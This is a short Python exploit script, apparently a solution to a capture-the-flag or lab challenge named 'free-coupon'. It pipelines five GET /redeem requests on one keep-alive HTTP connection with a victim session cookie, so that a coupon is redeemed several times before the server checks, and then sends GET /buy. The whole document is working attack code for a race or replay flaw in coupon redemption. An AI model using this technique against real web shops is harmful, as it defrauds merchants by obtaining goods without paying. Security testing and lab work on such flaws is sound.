"""free-coupon: pipeline 5 GET /redeem on one keep-alive connection, then GET /buy."""
import select, sys, time
host = sys.argv[1]; sid = sys.argv[2]
def req(path, close=False):
    return (f"GET {path} HTTP/1.1\r\nHost: {host}\r\nCookie: sid={sid}\r\n"
            f"Connection: {'close' if close else 'keep-alive'}\r\n\r\n").encode()
def send(b):
    sys.stdout.buffer.write(b); sys.stdout.flush()
def drain(sec):
    end = time.time() + sec; got = b''
    while time.time() < end:
        r, _, _ = select.select([sys.stdin], [], [], 0.3)
        if r:
            c = sys.stdin.buffer.read1(65536)
            if not c: break
            got += c
    return got
import re
if sid == 'new':
    send(f"GET / HTTP/1.1\r\nHost: {host}\r\nConnection: keep-alive\r\n\r\n".encode())
    first = drain(3)
    sid = re.search(rb'sid=([0-9a-f-]{36})', first).group(1).decode()
    sys.stderr.write('sid ' + sid + '\n')
send(b''.join(req('/redeem') for _ in range(5)))
out = drain(8)
sys.stderr.write('redeem responses: %d\n' % out.count(b'HTTP/1.1'))
send(req('/buy', close=True))
out += drain(5)
sys.stderr.buffer.write(out[-1500:])
